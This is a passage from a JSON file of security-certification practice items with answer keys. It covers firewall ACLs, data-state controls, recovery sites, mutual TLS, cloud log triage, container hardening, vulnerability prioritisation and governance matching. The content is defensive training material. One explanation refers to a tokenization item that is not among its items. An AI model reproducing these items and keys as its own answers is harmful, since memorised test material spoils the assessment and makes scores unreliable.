source"},{"id":"r3","src":"10.40.200.0/24","dst":"10.40.10.10","port":"22","proto":"TCP","action":"Allow","correct":"Allow","locked":false,"description":"SSH from the management network"},{"id":"r4","src":"10.40.10.10","dst":"10.40.2.53","port":"53","proto":"UDP","action":"Allow","correct":"Allow","locked":false,"description":"DNS queries from the web tier"},{"id":"r5","src":"10.40.10.10","dst":"10.40.3.30","port":"514","proto":"UDP","action":"Allow","correct":"Allow","locked":false,"description":"Syslog to the SIEM"},{"id":"r6","src":"ANY","dst":"10.40.10.10","port":"ANY","proto":"ANY","action":"Allow","correct":"Deny","locked":false,"description":"All other traffic"},{"id":"r7","src":"10.40.10.10","dst":"10.40.0.0/16","port":"ANY","proto":"ANY","action":"Deny","correct":"Deny","locked":true,"description":"Web tier to internal network"}],"explanation":"Only the load balancer should reach 443, so a permit-any rule above the default deny would let clients bypass the proxy. SSH is limited to management, DNS and syslog are outbound permits to named hosts, and the internal block plus default deny close the rest. The pre-configured internal block is correct and locked.","reference":"Objective 3.2 - Infrastructure security"},{"id":"pbq042","type":"pbq-firewall","domain":"3.0","obj":"3.2","title":"Guest Wireless ACL","scenario":"The guest wireless network is 172.20.50.0/24 behind a firewall. Guests must reach the internet over HTTPS and DNS, must never reach the corporate ranges 10.0.0.0/8 or 172.20.0.0/16, and the guest support kiosk at 172.20.50.10 must reach the ticketing system at 10.20.7.40 on 443. Everything else must be denied.","rules":[{"id":"r1","src":"172.20.50.0/24","dst":"ANY","port":"443","proto":"TCP","action":"Allow","correct":"Allow","locked":false,"description":"Guest HTTPS to the internet"},{"id":"r2","src":"172.20.50.0/24","dst":"ANY","port":"53","proto":"UDP","action":"Allow","correct":"Allow","locked":false,"description":"Guest DNS"},{"id":"r3","src":"172.20.50.0/24","dst":"10.0.0.0/8","port":"ANY","proto":"ANY","action":"Allow","correct":"Deny","locked":false,"description":"Guest to 10.0.0.0/8"},{"id":"r4","src":"172.20.50.0/24","dst":"172.20.0.0/16","port":"ANY","proto":"ANY","action":"Allow","correct":"Deny","locked":false,"description":"Guest to 172.20.0.0/16"},{"id":"r5","src":"172.20.50.10","dst":"10.20.7.40","port":"443","proto":"TCP","action":"Allow","correct":"Allow","locked":false,"description":"Kiosk to ticketing system"},{"id":"r6","src":"ANY","dst":"172.20.50.0/24","port":"ANY","proto":"ANY","action":"Allow","correct":"Deny","locked":false,"description":"Inbound to the guest network"},{"id":"r7","src":"172.20.50.0/24","dst":"ANY","port":"ANY","proto":"ANY","action":"Allow","correct":"Deny","locked":false,"description":"All other traffic"}],"explanation":"The guest network needs only outbound HTTPS and DNS, with explicit denies for both internal ranges before any broad permit. The kiosk needs a narrow exception to one host and port. Inbound traffic and everything else fall to the default deny, so the guest network cannot reach corporate systems or accept connections.","reference":"Objective 3.2 - Infrastructure security"},{"id":"pbq043","type":"pbq-placement","domain":"3.0","obj":"3.3","title":"Data State Controls","scenario":"A data-protection review maps controls to the state of the data they protect. Place each control in the zone for the data state it primarily protects.","items":[{"id":"d1","label":"AES-XTS encryption applied by the disk controller","icon":"shield","correct":"rest"},{"id":"d2","label":"Object-locked bucket with versioning and KMS-managed keys","icon":"cloud","correct":"rest"},{"id":"d3","label":"TLS 1.3 between the client and the web tier","icon":"file","correct":"transit"},{"id":"d4","label":"Mutual TLS between microservices","icon":"grid","correct":"transit"},{"id":"d5","label":"IPsec tunnel between two sites","icon":"cloud","correct":"transit"},{"id":"d6","label":"Confidential computing enclave for in-memory processing","icon":"shield","correct":"use"},{"id":"d7","label":"Masking card numbers on screen while an agent works on the record","icon":"target","correct":"use"},{"id":"d8","label":"Field-level encryption decrypted only inside the application process","icon":"file","correct":"use"},{"id":"d9","label":"Cryptographic erasure of a decommissioned SSD","icon":"trash","correct":"disposal"},{"id":"d10","label":"Physical shredding with a certificate of destruction","icon":"trash","correct":"disposal"}],"zones":[{"id":"rest","label":"Data at rest","desc":"Stored on media"},{"id":"transit","label":"Data in transit","desc":"Moving across a network"},{"id":"use","label":"Data in use","desc":"Being processed in memory"},{"id":"disposal","label":"Data at disposal","desc":"Being sanitised or destroyed"}],"explanation":"At rest covers stored media and objects, in transit covers data on the wire, in use covers data being processed in memory or by a trusted execution environment, and disposal covers sanitisation and destruction. Tokenization before processing prevents the analytics job from ever holding the real value, which places it with in-use protections.","reference":"Objective 3.3 - Data protection"},{"id":"pbq044","type":"pbq-placement","domain":"3.0","obj":"3.4","title":"Recovery Site Classification","scenario":"A business-continuity plan lists nine recovery capabilities. Place each one in the site classification it describes.","items":[{"id":"s1","label":"Fully equipped servers, current replicated data and automatic failover","icon":"refresh","correct":"hot"},{"id":"s2","label":"Staff can switch production traffic to a mirrored environment within minutes","icon":"target","correct":"hot"},{"id":"s3","label":"Servers installed and patched, but data restored from last night's backups","icon":"grid","correct":"warm"},{"id":"s4","label":"Rack space, power and network ready; data restore takes several hours","icon":"file","correct":"warm"},{"id":"s5","label":"An empty building with power and cooling, hardware procured after invocation","icon":"home","correct":"cold"},{"id":"s6","label":"A leased floor with power and cooling; servers shipped after invocation","icon":"cloud","correct":"cold"},{"id":"s7","label":"A contract for space only, with equipment bought after a disaster","icon":"trash","correct":"cold"},{"id":"s8","label":"A second region running the database in active-active mode","icon":"refresh","correct":"hot"},{"id":"s9","label":"A shared recovery suite with desks and phones but no IT equipment","icon":"home","correct":"cold"}],"zones":[{"id":"hot","label":"Hot site","desc":"Ready now, near-zero downtime"},{"id":"warm","label":"Warm site","desc":"Prepared facility, data restore needed"},{"id":"cold","label":"Cold site","desc":"Space and utilities only"}],"explanation":"A hot site has equipment, current data and a fast switchover; a warm site has equipment but relies on restoring backups; a cold site has only space, power and connectivity, so hardware and data must be brought in. Cost and recovery time rise together as you move from cold to hot.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"pbq045","type":"pbq-compliance","domain":"3.0","obj":"3.4","title":"Resilience Requirement Matching","scenario":"A continuity review lists eight requirements. Match each requirement to the control that satisfies it MOST directly.","pairs":[{"id":"r1","scenario":"Payments must survive the loss of a single availability zone with no data loss.","correct":"Synchronous replication across zones"},{"id":"r2","scenario":"The service must tolerate the failure of one power supply in each server.","correct":"Redundant power supplies"},{"id":"r3","scenario":"Servers must keep running for ten minutes while the generator starts.","correct":"Uninterruptible power supply"},{"id":"r4","scenario":"Ransomware must not be able to encrypt the backup repository.","correct":"Immutable, object-locked backups"},{"id":"r5","scenario":"A corrupted release must be reversible within fifteen minutes.","correct":"Documented backout plan with image rollback"},{"id":"r6","scenario":"Data must survive a fire that destroys the primary datacentre.","correct":"Off-site or cross-region backup copies"},{"id":"r7","scenario":"A failed node must be replaced without manual intervention.","correct":"Automatic failover and health checks"},{"id":"r8","scenario":"Restoration steps must be proven to work before an incident.","correct":"Scheduled recovery testing and exercises"}],"frameworks":["Synchronous replication across zones","Redundant power supplies","Uninterruptible power supply","Immutable, object-locked backups","Documented backout plan with image rollback","Off-site or cross-region backup copies","Automatic failover and health checks","Scheduled recovery testing and exercises"],"explanation":"Replication protects current data across zones, redundant components absorb hardware failures, a UPS covers the gap before a generator starts, immutability blocks ransomware, a backout plan reverses bad releases, off-site copies survive site loss, automation replaces failed nodes, and testing proves the whole plan works.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"pbq046","type":"pbq-crypto","domain":"3.0","obj":"3.3","title":"PKI and TLS Decisions","scenario":"An engineering team is standing up mutual TLS between an internal API gateway and ten microservices, using an internal certificate authority. Choose the correct option at each decision point.","nodes":[{"id":"n1","icon":"file","question":"Certificate profile for ten services under a single internal domain","options":["One certificate per host with the hostname in the SAN","One wildcard certificate shared by every service","One SAN certificate listing all ten services, shared by all","Self-signed certificates pinned by each client"],"correct":"One certificate per host with the hostname in the SAN"},{"id":"n2","icon":"shield","question":"Trust anchor for the services","options":["Install the internal root CA in each service's trust store","Install each service's leaf certificate in every trust store","Trust the public CA bundle and issue internal names publicly","Pin the issuing CA's certificate and skip chain validation"],"correct":"Install the internal root CA in each service's trust store"},{"id":"n3","icon":"refresh","question":"Revocation checking for a service whose key may be compromised","options":["Publish the serial in the CA's CRL and support OCSP","Reissue the certificate without revoking the old one","Remove the certificate from the service and wait for expiry","Rotate the service's API key and keep the certificate"],"correct":"Publish the serial in the CA's CRL and support OCSP"},{"id":"n4","icon":"grid","question":"Key algorithm and exchange for TLS 1.3 between services","options":["ECDHE key exchange with AES-256-GCM","RSA key exchange with AES-256-GCM","Static DH key exchange with AES-128-CBC","ECDHE key exchange with 3DES-CBC"],"correct":"ECDHE key exchange with AES-256-GCM"},{"id":"n5","icon":"check","question":"Client authentication for mutual TLS","options":["Each service presents a client certificate from the internal CA","Each service sends a shared API key in an HTTP header","The gateway trusts connections from the service subnet","Each service authenticates with a long random password"],"correct":"Each service presents a client certificate from the internal CA"}],"explanation":"Per-host certificates with SANs allow independent rotation and revocation, and every participant trusts the internal root. Revocation must be published through CRL and OCSP, modern TLS uses ECDHE for forward secrecy with an AEAD cipher, and mutual TLS identifies the client by certificate rather than by network location or a shared secret.","reference":"Objective 3.3 - Data protection"},{"id":"pbq047","type":"pbq-sequence","domain":"3.0","obj":"3.4","title":"Datacentre Failover Ordering","scenario":"A primary datacentre loses cooling and the incident team invokes the continuity plan. Order the activities from FIRST to LAST. One action does not belong in a controlled failover - place it in the Invalid Step zone.","items":[{"id":"f0","label":"Detect and confirm the event, then declare a disaster against the documented criteria","correctPosition":0},{"id":"f1","label":"Notify the incident commander, application owners and communications team","correctPosition":1},{"id":"f2","label":"Freeze changes and stop scheduled jobs that could write to the primary site","correctPosition":2},{"id":"f3","label":"Verify replication lag and confirm the recovery point on the secondary site","correctPosition":3},{"id":"f4","label":"Shift traffic through DNS and the load balancer to the secondary site","correctPosition":4},{"id":"f5","label":"Validate application health, authentication and integrations on the secondary site","correctPosition":5},{"id":"f6","label":"Communicate service restoration to users and open follow-up actions","correctPosition":6},{"id":"f7","label":"Review the event against recovery objectives and update the plan","correctPosition":7},{"id":"ch-invalid","label":"Delete the primary site's backups to avoid confusion during recovery","correctPosition":-1,"invalid":true}],"explanation":"Failover is declare, notify, freeze writes, verify the recovery point, shift traffic, validate services, communicate and review. Destroying the primary site's backups removes the ability to fail back and destroys evidence, so it is never a step.","reference":"Objective 3.4 - Resilience and recovery"},{"id":"pbq048","type":"pbq-log","domain":"3.0","obj":"3.2","title":"Cloud Control Plane Triage","scenario":"A cloud security alert fires on the production account shortly after a developer reports slow deployments. Review the control-plane audit logs and classify the incident, identify the actor, name the affected resource and choose the correct first response.","logs":[{"ts":"16:02:11","level":"info","msg":"AUDIT: AssumeRole principal=dev-ci-runner role=deploy role duration=1h"},{"ts":"16:04:30","level":"warn","msg":"AUDIT: AuthorizeSecurityGroupIngress group=sg-0a91c7 port=22 cidr=0.0.0.0/0"},{"ts":"16:04:31","level":"crit","msg":"POSTURE: rule 'ssh-not-public' now NON_COMPLIANT resource=sg-0a91c7"},{"ts":"16:05:02","level":"warn","msg":"AUDIT: ModifyDBInstance publiclyAccessible=true db=prod-orders"},{"ts":"16:06:44","level":"crit","msg":"THREAT-DETECT: Unusual SSH brute force from 198.51.100.61 to i-07bc21"},{"ts":"16:07:10","level":"warn","msg":"AUDIT: CreateAccessKey user=svc-backup"},{"ts":"16:07:52","level":"crit","msg":"AUDIT: AttachUserPolicy user=svc-backup policy=AdministratorAccess"},{"ts":"16:09:20","level":"info","msg":"FLOW: 10.60.4.12 -> 198.51.100.61:443 established, 88 MB outbound"},{"ts":"16:10:05","level":"warn","msg":"THREAT-DETECT: Credentials used from unfamiliar location for svc-backup"}],"attackTypes":["Compromised CI credentials used to open management access and escalate a service account","A volumetric DDoS against the load balancer","Cross-site scripting in the customer portal","A ransomware encryption sweep of object storage","An insider deleting production backups","DNS cache poisoning of the internal resolver"],"correctAttack":"Compromised CI credentials used to open management access and escalate a service account","affectedAssets":["sg-0a91c7 and the prod-orders database","The corporate VPN concentrator","The marketing website","The on-premises domain controller","The DNS resolver"],"correctAsset":"sg-0a91c7 and the prod-orders database","attackerIP":"198.51.100.61","remediations":["Revoke the CI role session, close the public ports, rotate the service-account keys and isolate the instance","Restart the load balancer to clear connections","Disable the cloud audit log to reduce log noise","Delete the svc-backup account without collecting evidence","Block all outbound traffic from the account permanently","Rebuild the marketing website"],"correctRemediation":"Revoke the CI role session, close the public ports, rotate the service-account keys and isolate the instance","explanation":"The chain starts with the deploy role opening SSH to the world and making the database public, then creating and elevating a service-account key, followed by inbound brute force and outbound data transfer. Containment must remove the session, close the exposure, rotate the keys and isolate the host while preserving evidence.","reference":"Objective 3.2 - Infrastructure security"},{"id":"pbq049","type":"pbq-placement","domain":"3.0","obj":"3.2","title":"Control Placement by Layer","scenario":"A defence-in-depth design assigns each control to the layer where it operates. Place each control in the correct zone.","items":[{"id":"l1","label":"802.1X port authentication","icon":"shield","correct":"l2"},{"id":"l2","label":"DHCP snooping and dynamic ARP inspection","icon":"grid","correct":"l2"},{"id":"l3","label":"VLAN segmentation on access switches","icon":"grid","correct":"l2"},{"id":"l4","label":"Security group restricting source addresses","icon":"cloud","correct":"l34"},{"id":"l5","label":"Network ACL denying inbound ports","icon":"file","correct":"l34"},{"id":"l6","label":"Rate limiting against a SYN flood","icon":"alert","correct":"l34"},{"id":"l7","label":"Web application firewall blocking injection patterns","icon":"file","correct":"l7"},{"id":"l8","label":"API gateway validating request schemas and tokens","icon":"check","correct":"l7"},{"id":"l9","label":"TLS termination with a modern cipher policy","icon":"shield","correct":"l7"},{"id":"l10","label":"Endpoint detection and response on the host","icon":"target","correct":"endpoint"},{"id":"l11","label":"Application allowlisting","icon":"file","correct":"endpoint"},{"id":"l12","label":"Full-disk encryption with a TPM-bound key","icon":"file","correct":"endpoint"}],"zones":[{"id":"l2","label":"Layer 2 - data link","desc":"Switching, ARP, port admission"},{"id":"l34","label":"Layer 3/4 - network and transport","desc":"Addressing, routing, ports, floods"},{"id":"l7","label":"Layer 7 - application","desc":"HTTP, APIs, TLS policy"},{"id":"endpoint","label":"Endpoint","desc":"Controls running on the host"}],"explanation":"Port admission, ARP and VLAN controls work at layer 2; address, port and flood controls at layers 3 and 4; HTTP, API and TLS policy at layer 7; and controls that run in the host operating system belong to the endpoint layer.","reference":"Objective 3.2 - Infrastructure security"},{"id":"pbq050","type":"pbq-terminal","domain":"3.0","obj":"3.1","title":"Container Hardening Review","scenario":"A platform engineer reviews a deployment before it is promoted to production. Study the captured command output and answer the questions.","evidence":{"type":"terminal","title":"Build host - deployment review (captured)","lines":[{"ts":"10:12:03","host":"build01","user":"platform","cmd":"docker inspect web --format '{{.HostConfig.Privileged}} {{.Config.User}}'","out":["true","root"]},{"ts":"10:12:40","host":"build01","user":"platform","cmd":"docker images --format '{{.Repository}}:{{.Tag}} {{.Size}}'","out":["acme/web:latest 1.42GB","acme/web:2026.11.1 1.42GB","postgres:16 438MB"]},{"ts":"10:13:11","host":"build01","user":"platform","cmd":"docker history --no-trunc acme/web:latest | head -3","out":["... /bin/sh -c apt-get install curl wget netcat nmap","... /bin/sh -c pip install -r requirements.txt","... ADD . /app"]},{"ts":"10:13:52","host":"build01","user":"platform","cmd":"kubectl get pod web-7f9 -o jsonpath='{.spec.containers[*].securityContext}'","out":["{}"]},{"ts":"10:14:30","host":"build01","user":"platform","cmd":"kubectl get networkpolicy -A","out":["No resources found in default namespace."]}]},"tasks":[{"id":"t1","prompt":"Which configuration presents the greatest container-escape risk?","options":["The container runs with privileged=true as root","The container runs as root without privileged mode","The pod has no CPU or memory limits","The image uses a mutable latest-style tag"],"correct":"The container runs with privileged=true as root","explain":"A privileged container has broad access to host devices and kernel capabilities, which makes escape far easier."},{"id":"t2","prompt":"Which practice in the image history should be removed?","options":["Installing wget, netcat and nmap in the runtime image","Installing dependencies with pip without pinned versions","Copying the application source with ADD instead of COPY","Running apt-get update in a separate layer"],"correct":"Installing wget, netcat and nmap in the runtime image","explain":"Diagnostic and offensive tooling in the runtime image enlarges the attack surface and gives an intruder ready-made utilities."},{"id":"t3","prompt":"What does the empty pod securityContext indicate?","options":["No runAsNonRoot or read-only filesystem settings are applied","The pod inherits a restricted profile from the namespace","Seccomp and AppArmor profiles are applied by default","The pod runs with all Linux capabilities dropped"],"correct":"No runAsNonRoot or read-only filesystem settings are applied","explain":"An empty security context means the container keeps the image defaults, typically root and a writable filesystem."},{"id":"t4","prompt":"Which control should be added to limit lateral movement between pods?","options":["A default-deny NetworkPolicy with explicit allows","A separate namespace for each workload","A service mesh with mTLS but allow-all policies","Pod security admission set to restricted"],"correct":"A default-deny NetworkPolicy with explicit allows","explain":"With no NetworkPolicy, every pod can reach every pod; default deny plus explicit rules segments the cluster."}],"explanation":"Privileged root containers, offensive tooling baked into the runtime image, missing security contexts and unrestricted pod-to-pod traffic are the four findings. Hardening means non-root users with dropped capabilities, a minimal runtime image, a restrictive security context and default-deny network policy.","reference":"Objective 3.1 - Architecture models"},{"id":"pbq051","type":"pbq-vulnscan","domain":"4.0","obj":"4.3","title":"Vulnerability Prioritisation and Remediation","scenario":"A quarterly authenticated scan returned six findings. Place the three findings that must be remediated first into the priority queue in order (1 = most urgent), then assign the correct remediation action to each remaining finding.","findings":[{"id":"v1","cve":"CVE-2026-31104","cvss":9.8,"asset":"Public VPN gateway","assetCrit":"High","exploit":"Active","system":"Pre-authentication remote code execution","action":"","correctAction":"Patch","priority":1},{"id":"v2","cve":"CVE-2026-28811","cvss":8.1,"asset":"Internet-facing mail gateway","assetCrit":"High","exploit":"Active","system":"Authentication bypass in webmail","action":"","correctAction":"Patch","priority":2},{"id":"v3","cve":"CVE-2025-40122","cvss":7.5,"asset":"Domain controller","assetCrit":"High","exploit":"PoC","system":"Privilege escalation via Kerberos relay","action":"","correctAction":"Patch","priority":3},{"id":"v4","cve":"CVE-2024-19882","cvss":6.5,"asset":"Developer workstation","assetCrit":"Low","exploit":"None","system":"Local information disclosure in an editor plugin","action":"","correctAction":"Accept risk"},{"id":"v5","cve":"N/A","cvss":5.3,"asset":"Legacy label printer","assetCrit":"Low","exploit":"None","system":"Default SNMP community string, isolated VLAN","action":"","correctAction":"Compensating control"},{"id":"v6","cve":"CVE-2023-77213","cvss":7.2,"asset":"Test lab jump host","assetCrit":"Low","exploit":"None","system":"Local privilege escalation, no route to production","action":"","correctAction":"Mitigate"}],"remediationOptions":["Patch","Accept risk","Compensating control","Mitigate","Transfer risk"],"prioritySlots":3,"correctPriority":["v1","v2","v3"],"explanation":"Priority follows exposure and exploitation, not raw CVSS alone: a public, actively exploited pre-auth RCE comes first, then the internet-facing authentication bypass, then the high-value domain controller with a public proof of concept. The isolated low-value findings can be accepted, mitigated or covered by a compensating control.","reference":"Objective 4.3 - Vulnerability management"},{"id":"pbq052","type":"pbq-placement","domain":"4.0","obj":"4.9","title":"Evidence Source Selection","scenario":"An investigation must answer four questions. Place each evidence source in the zone for the question it is BEST suited to answer.","items":[{"id":"e1","label":"Capture of active TCP sessions and running processes","icon":"grid","correct":"live"},{"id":"e2","label":"Bit-level copy of the server disk","icon":"shield","correct":"disk"},{"id":"e3","label":"NetFlow and IPFIX records from the core switches","icon":"cloud","correct":"flow"},{"id":"e4","label":"Firewall and proxy logs retained for 400 days","icon":"file","correct":"logs"},{"id":"e5","label":"CCTV footage of the server room door","icon":"target","correct":"physical"},{"id":"e6","label":"Door-badge access records and HR roster","icon":"home","correct":"physical"},{"id":"e7","label":"Memory dump taken before shutdown","icon":"clock","correct":"live"},{"id":"e8","label":"Snapshot of the virtual machine taken at the time of the alert","icon":"refresh","correct":"disk"},{"id":"e9","label":"SIEM correlation of authentication events across systems","icon":"check","correct":"logs"},{"id":"e10","label":"Which internal hosts contacted a known malicious address","icon":"alert","correct":"flow"}],"zones":[{"id":"live","label":"Live system state","desc":"Volatile memory and connections"},{"id":"disk","label":"Stored host data","desc":"Disk, image or snapshot"},{"id":"flow","label":"Network metadata","desc":"Who talked to whom, how much"},{"id":"logs","label":"Application and event logs","desc":"Recorded events and authentication"},{"id":"physical","label":"Physical and personnel records","desc":"Access control and presence"}],"explanation":"Volatile state answers what was running and connected, disk images and snapshots show stored artefacts, flow records show communication patterns and volumes without payload, logs show recorded authentication and application events, and badge or CCTV records establish who was physically present.","reference":"Objective 4.9 - Investigative data sources"},{"id":"pbq053","type":"pbq-compliance","domain":"5.0","obj":"5.1","title":"Governance Artifact Matching","scenario":"A new security programme is being documented. Match each described artifact to the governance category it represents.","pairs":[{"id":"g1","scenario":"Management states that only approved software may run on corporate endpoints, with no technical detail.","correct":"Policy"},{"id":"g2","scenario":"All laptops must use full-disk encryption with AES-256 and a TPM-bound key.","correct":"Standard"},{"id":"g3","scenario":"Step-by-step instructions for enrolling a laptop in the management platform.","correct":"Procedure"},{"id":"g4","scenario":"Recommended, non-mandatory practice for handling removable media.","correct":"Guideline"},{"id":"g5","scenario":"The approved configuration values against which servers are audited.","correct":"Baseline"},{"id":"g6","scenario":"A published structure of controls used as the reference for the programme (for example NIST CSF).","correct":"Framework"},{"id":"g7","scenario":"A legal obligation imposed by a government body on the handling of personal data.","correct":"Regulation"},{"id":"g8","scenario":"A signed record of intent between two parties that is not a binding service commitment.","correct":"Memorandum of understanding"}],"frameworks":["Policy","Standard","Procedure","Guideline","Baseline","Framework","Regulation","Memorandum of understanding"],"explanation":"Policy states intent, standards set mandatory measurable requirements, procedures give the steps, guidelines are recommended practice, baselines are the approved configuration, frameworks structure controls, regulations are externally imposed law, and an MOU records intent without enforceable service targets.","reference":"Objective 5.1 - Security governance"},{"id":"pbq054","type":"pbq-compliance","domain":"5.0","obj":"5.2","title":"Risk Treatment Decisions","scenario":"A risk committee reviews eight entries in the risk register. Match each decision to the treatment it represents.","pairs":[{"id":"t1","scenario":"The team disables a legacy file-transfer service rather than securing it.","correct":"Avoid"},{"id":"t2","scenario":"The company declines to launch a product line because the fraud exposure exceeds its risk appetite.","correct":"Avoid"},{"id":"t3","scenario":"MFA is deployed on the VPN to reduce the likelihood of credential abuse.","correct":"Mitigate"},{"id":"t4","scenario":"Endpoint detection is added to shorten dwell time and limit impact.","correct":"Mitigate"},{"id":"t5","scenario":"Cyber-insurance is purchased to cover ransomware losses.","correct":"Transfer"},{"id":"t6","scenario":"A liability clause moves contractual penalties to the managed service provider.","correct":"Transfer"},{"id":"t7","scenario":"A low-value isolated lab host is left unpatched and reviewed annually.","correct":"Accept"},{"id":"t8","scenario":"The board approves continuing operation of a medium risk because the cost of control exceeds the loss expectancy.","correct":"Accept"}],"frameworks":["Avoid","Mitigate","Transfer","Accept"],"explanation":"Avoidance removes the activity or asset, mitigation reduces likelihood or impact, transfer shifts the financial consequence (insurance, contractual liability), and acceptance acknowledges the exposure with an accountable decision. Acceptance must be a documented decision by the risk owner, not silent neglect.","reference":"Objective 5.2 - Risk management"},{"id":"pbq055","type":"pbq-compliance","domain":"5.0","obj":"5.3","title":"Third-Party Agreement Matching","scenario":"A vendor-management team is assembling a contract pack. Match each requirement to the agreement or clause that satisfies it.","pairs":[{"id":"p1","scenario":"The vendor must meet 99.95% uptime with service credits when it does not.","correct":"Service level agreement"},{"id":"p2","scenario":"The customer may audit the vendor's controls and records with reasonable notice.","correct":"Right-to-audit clause"},{"id":"p3","scenario":"Neither party may disclose the other's confidential information.","correct":"Non-disclosure agreement"},{"id":"p4","scenario":"The vendor will deliver a migration project with defined milestones and deliverables.","correct":"Statement of work"},{"id":"p5","scenario":"The overall master terms that govern the ongoing relationship across multiple orders.","correct":"Master service agreement"},{"id":"p6","scenario":"Two companies forming a joint venture agree how they will share profits, losses and responsibilities.","correct":"Business partners agreement"},{"id":"p7","scenario":"The two organisations record their intention to share threat intelligence without enforceable targets.","correct":"Memorandum of understanding"},{"id":"p8","scenario":"The vendor must return data in a usable format and certify its destruction at exit.","correct":"Data return and destruction clause"}],"frameworks":["Service level agreement","Right-to-audit clause","Non-disclosure agreement","Statement of work","Master service agreement","Business partners agreement","Memorandum of understanding","Data return and destruction clause"],"explanation":"Each agreement has a distinct job: SLA for measurable service, audit rights for verification, NDA for confidentiality, SOW for project deliverables, MSA for the master relationship, BPA for a partnership that shares profits, losses and responsibilities, MOU for non-binding intent and a data-return clause for exit.","reference":"Objective 5.3 - Third-party risk"},{"id":"pbq056","type":"pbq-compliance","domain":"5.0","obj":"5.5","title":"Assessment Type Selection","scenario":"A governance team plans its assurance activities for the year. Match each objective to the assessment type that best achieves it.","pairs":[{"id":"s1","scenario":"Confirm that the organisation's own controls meet its internal standard and report to management.","correct":"Internal audit"},{"id":"s2","scenario":"Provide an independent opinion against a published framework for regulators and customers.","correct":"External audit"},{"id":"s3","scenario":"Prove whether a specific vulnerability can actually be exploited to reach customer data.","correct":"Penetration test"},{"id":"s4","scenario":"Enumerate missing patches and exposures across 4,000 hosts on a schedule.","correct":"Vulnerability assessment"},{"id":"s5","scenario":"Rehearse decision-making and communications for a ransomware scenario without touching production.","correct":"Tabletop exercise"},{"id":"s6","scenario":"Check the cloud tenant against the organisation's hardening baseline as evidence for an upcoming review.","correct":"Configuration compliance assessment"},{"id":"s7","scenario":"Obtain an independent report on controls over a period for a service provider.","correct":"SOC 2 Type II report"},{"id":"s8","scenario":"Test whether staff report and respond to simulated phishing correctly.","correct":"Phishing simulation"}],"frameworks":["Internal audit","External audit","Penetration test","Vulnerability assessment","Tabletop exercise","Configuration compliance assessment","SOC 2 Type II report","Phishing simulation"],"explanation":"Assurance activities differ by independence, depth and evidence: internal audit for management assurance, external audit for independent opinion, penetration testing for demonstrable exploitation, vulnerability assessment for breadth of exposure, tabletops for decision rehearsal, configuration assessment for baseline compliance, SOC 2 Type II for a period of operating effectiveness at a provider, and simulations for human behaviour.","reference":"Objective 5.5 - Audits and assessments"},{"id":"pbq057","type":"pbq-placement","domain":"5.0","obj":"5.2","title":"Risk Response Classification","scenario":"A risk workshop produces ten decisions. Place each decision in the zone for the treatment it represents.","items":[{"id":"r1","label":"Retire the ageing payroll system instead of migrating it","icon":"trash","correct":"avoid"},{"id":"r2","label":"Do not bid for a contract that requires processing data we cannot protect","icon":"file","correct":"avoid"},{"id":"r3","label":"Deploy MFA to reduce the likelihood of account takeover","icon":"shield","correct":"mitigate"},{"id":"r4","label":"Add a WAF rule set to block exploitation of a known flaw","icon":"alert","correct":"mitigate"},{"id":"r5","label":"Buy cyber-insurance for third-party liability","icon":"check","correct":"transfer"},{"id":"r6","label":"Require the outsourced service provider to accept liability for breaches","icon":"cloud","correct":"transfer"},{"id":"r7","label":"Approve a documented exception for an isolated legacy device","icon":"file","correct":"accept"},{"id":"r8","label":"Keep a low-value test system on a known flaw until it is decommissioned next quarter, reviewed monthly","icon":"clock","correct":"accept"},{"id":"r9","label":"Isolate an unsupported MRI workstation behind a firewall and restrict its traffic","icon":"shield","correct":"mitigate"},{"id":"r10","label":"Stop storing card numbers entirely and rely on hosted payment fields","icon":"trash","correct":"avoid"}],"zones":[{"id":"avoid","label":"Avoid","desc":"Remove the activity or asset"},{"id":"mitigate","label":"Mitigate","desc":"Reduce likelihood or impact"},{"id":"transfer","label":"Transfer","desc":"Shift financial consequence"},{"id":"accept","label":"Accept","desc":"Documented decision to carry the risk"}],"explanation":"Avoidance removes the exposure, mitigation adds controls that lower likelihood or impact, transfer moves the financial consequence to an insurer or contract, and acceptance is a recorded decision to live with the exposure. Segmentation around an unpatchable device is mitigation, not avoidance, because the activity continues.","reference":"Objective 5.2 - Risk management"},{"id":"pbq058","type":"pbq-placement","domain":"5.0","obj":"5.5","title":"Audit Evidence Classification","scenario":"An auditor gathers evidence for a controls review. Place each piece of evidence in the zone for the technique used to obtain it.","items":[{"id":"a1","label":"Signed access-approval tickets sampled for the quarter","icon":"file","correct":"inspection"},{"id":"a2","label":"The current password configuration exported from the directory","icon":"shield","correct":"inspection"},{"id":"a3","label":"The auditor asks the SOC manager how alerts are escalated and takes notes","icon":"target","correct":"inquiry"},{"id":"a4","label":"The auditor asks an analyst to describe the triage process during a shift","icon":"home","correct":"inquiry"},{"id":"a5","label":"The auditor watches an analyst triage a live alert","icon":"clock","correct":"observation"},{"id":"a6","label":"The auditor views the badge system as an employee badges into the server room","icon":"grid","correct":"observation"},{"id":"a7","label":"The auditor re-runs the quarterly access review from the source data","icon":"refresh","correct":"reperformance"},{"id":"a8","label":"The auditor re-executes a backup restoration to confirm it works","icon":"check","correct":"reperformance"},{"id":"a9","label":"The auditor reads the signed information security policy","icon":"file","correct":"inspection"},{"id":"a10","label":"The auditor repeats the configuration check on a second sample of hosts","icon":"refresh","correct":"reperformance"}],"zones":[{"id":"inspection","label":"Inspection of records","desc":"Reviewing documents and configurations"},{"id":"inquiry","label":"Inquiry","desc":"Asking people and recording answers"},{"id":"observation","label":"Observation","desc":"Watching a process happen"},{"id":"reperformance","label":"Reperformance","desc":"Independently executing the control"}],"explanation":"Inspection examines documents and configurations, inquiry collects statements from staff, observation watches the control operate, and reperformance independently executes the control to see whether it produces the expected result. Inquiry alone is the weakest evidence because it relies on what someone says rather than what happened.","reference":"Objective 5.5 - Audits and assessments"},{"id":"pbq059","type":"pbq-placement","domain":"5.0","obj":"5.6","title":"Awareness Training Type","scenario":"A security awareness programme defines several training interventions. Place each intervention in the zone for the training type it represents.","items":[{"id":"w1","label":"Security induction completed before a new starter receives production access","icon":"study","correct":"initial"},{"id":"w2","label":"Annual refresher on phishing, data handling and reporting","icon":"refresh","correct":"recurring"},{"id":"w3","label":"Monthly five-minute microlearning delivered in the collaboration tool","icon":"clock","correct":"recurring"},{"id":"w4","label":"Extra session after an employee approved an unexpected MFA prompt","icon":"alert","correct":"corrective"},{"id":"w5","label":"Targeted coaching after a third failed phishing simulation","icon":"target","correct":"corrective"},{"id":"w6","label":"Secure coding and secrets-handling course for 